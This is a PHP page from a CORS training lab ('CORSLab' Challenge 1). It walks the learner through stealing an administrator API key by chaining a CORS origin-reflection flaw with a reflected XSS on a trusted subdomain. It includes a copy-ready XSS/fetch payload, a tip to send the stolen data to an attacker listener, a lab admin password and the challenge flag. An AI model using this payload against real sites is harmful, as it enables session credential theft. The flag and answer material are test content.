<?php
require_once 'config.php';

if (session_status() === PHP_SESSION_NONE) session_start();

if (!isset($_SESSION['user_id'])) {
    header('Location: login.php');
    exit;
}


$challengeId = 1;
$state = getChallengeState($challengeId);
$executed = isChallengeExecuted($challengeId);
$executionFile = getExecutionFile($challengeId);

$msg = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['submitted_key'])) {
    $submitted = trim($_POST['submitted_key']);

    $stmt = $pdo->prepare("SELECT * FROM users WHERE username = 'administrator'");
    $stmt->execute();
    $admin = $stmt->fetch(PDO::FETCH_ASSOC);

    if ($submitted === '') {
        $msg = 'Enter a key to submit';
    } elseif ($submitted === $admin['api_key']) {
        markChallengeSolved($challengeId, 'submitted the administrator API key, obtained cross-origin via the stock subdomain XSS');
        $msg = 'Correct! That is the administrator API key.';
    } else {
        $msg = 'That does not match the administrator API key';
    }
}



$state = getChallengeState($challengeId);
$executed = isChallengeExecuted($challengeId);
$executionFile = getExecutionFile($challengeId);

$user = currentUser($pdo);
?>








<!DOCTYPE html>
<html lang="en" dir="ltr">
<head>
    <meta charset="UTF-8">
    <title>Challenge 1 - CORS With Trusted Insecure Protocols</title>

    <link rel="stylesheet" href="style.css">



    <script>
        function toggleHint(n) {
            var el = document.getElementById('hint' + n);
            el.style.display = el.style.display === 'none' ? 'block' : 'none';
        }


        function copyPayload() {
            var t = document.getElementById('payload').innerText;
            navigator.clipboard.writeText(t);
        }
    </script>

</head>



<body>
<header>
    <h1>CORSLab</h1>

    <div class="score-badge <?= getScore() >= 100 ? 'complete' : '' ?>">
        <?= getScore() ?> / 100
    </div>
</header>

<nav>
    <a href="index.php">Home</a>
    <a href="scenarios.php">Scenarios</a>
    <a href="dashboard.php">Dashboard</a>
</nav>



<main>
    <div class="card">
        <h2>
            Challenge 1 CORS With Trusted Insecure Protocols
            <span style="color:#4dff4d;font-size:14px;">[100 pts]</span>
        </h2>

        <div class="challenge-section">
            <h3>Objective</h3>
            <p>Steal the administrators API key using a CORS misconfiguration
                 without ever logging in as administrator yourself in your main browser session
                  then submit that key below</p>
        </div>


        <div class="challenge-section">
            <h3>Description</h3>

            <p><code>accountdetails.php</code> returns whoever is currently logged ins API key as JSON
             and sets CORS headers based on the request Origin header Its meant to only trust HTTPS subdomains of 
              <code>zdomain.test</code>
               but the check accepts <code>http://</code> just as readily as 
               <code>https://</code>, and reflects the Origin verbatim into 
               <code>AccessControlAllow Origin


              </code> alongside <code>Access Control Allow Credentials: true</code>.</p>

            <p>That alone isn't exploitable from an arbitrary outside site
                 (an attacker's own origin still won't match the pattern)
                 but <a href="/stock.php?productId=1&storeId=1">the stock checker</a>
                 which lives on the trusted subdomain, has a reflected XSS bug in its
                 <code>productId</code> parameter
                Getting JavaScript to run in that subdomains origin is enough to satisfy the CORS check and read the response from
                 <code>accountdetails.php</code>
                including another user's API key, as long as that user's browser is the one making the request  </p>
        </div>




        <div class="challenge-section">
            <h3>Setting up the test (two browser contexts)</h3>

            <p>In a real attack you wouldnt know the administrators password; here to let you verify your own exploit chain end to end, log in as <code>administrator</code> / <code>jT6y_wQ3nRp8</code> in a second, separate browser context (a private/incognito window works well). That session plays the role of the victim whose key you're stealing. Your main session stays logged in as <code>wiener</code>, matching how the original lab starts you off.</p>
        </div>


        <div class="challenge-section">
            <h3>Hints</h3>

            <button class="hint-btn" onclick="toggleHint(1)">Show Hint 1</button>

            <div id="hint1" class="hint-box">
                Confirm the CORS bug first: send a request to <code>accountdetails.php</code> with an <code>Origin: http://stock.zdomain.test:8093</code> header (a proxy tool or the browser console both work) and check whether it gets reflected back in <code>Access-Control-Allow-Origin</code>.
            </div>

            <button class="hint-btn" onclick="toggleHint(2)">Show Hint 2</button>

            <div id="hint2" class="hint-box">
                Confirm the XSS separately: visit <code>stock.php?productId=&lt;script&gt;alert(1)&lt;/script&gt;</code> and see if the alert fires.
            </div>

            <button class="hint-btn" onclick="toggleHint(3)">Show Hint 3</button>

            <div id="hint3" class="hint-box">
                Chain them: the payload below needs to run inside the stock subdomain's origin (via the XSS), then fetch accountdetails.php with credentials included, then reveal the result to you somehow (an alert is the simplest way to see it while testing).
            </div>
        </div>



        <div class="challenge-section">
            <h3>Payload</h3>

            <div class="payload-box">
                <button class="copy-btn" onclick="copyPayload()">Copy</button>

                <pre id="payload">http://stock.zdomain.test:8093/stock.php?productId=1&lt;script&gt;
fetch('http://zdomain.test:8093/accountdetails.php', {credentials:'include'})
  .then(r =&gt; r.text())
  .then(t =&gt; alert(t));
&lt;/script&gt;&storeId=1</pre>
            </div>
            

            <p class="small">This is a URL, not a form; visit it directly 
                (or via <code>document.location = "..."</code> from any hosted page)
                 while logged in as administrator in that context
                  The alert will contain the JSON response with the administrator's api_key.</p>


            <p class="small">For a fuller simulation matching the original lab replace the 
                <code>alert(t)</code> line with something that sends <code>t</code> 
                to a listener you control on another host the same way an attacker would 
                deliver results back to themselves without the victim noticing anything</p>
        </div>



        <?php if ($msg): ?>
            <div class="msg <?= str_contains($msg, 'Correct') ? 'success' : 'error' ?>">
                <?= htmlspecialchars($msg) ?>
            </div>
        <?php endif; ?>






        <?php if ($executed): ?>
            <div class="status-box executed">
                [OK] Exploitation Verified: <?= htmlspecialchars($executionFile) ?> +100 pts
            </div>

            <div class="msg flag">
                FLAG CATF{cors_01_trusted_insecure_protocols_saly_alal_ELNABY}
            </div>
        <?php else: ?>
            <div class="status-box">
                [PENDING] Status: <?= ucfirst(str_replace('_', ' ', $state)) ?>. Your own API key (for reference, this is not the target): <?= htmlspecialchars($user['api_key']) ?>
            </div>
        <?php endif; ?>




        <form method="POST" action="challenge1.php" style="margin-top:16px;">
            <label>Administrator API key you obtained</label>
            <input type="text" name="submitted_key" placeholder="paste the stolen key here">
            <button type="submit">Submit Key</button>
        </form>

        <div class="next-challenge">

            <a href="scenarios.php">ChallengeCompleted</a>
        </div>
    </div>
</main>




<footer>CORSLab Training Lab

</footer>
</body>

</html>





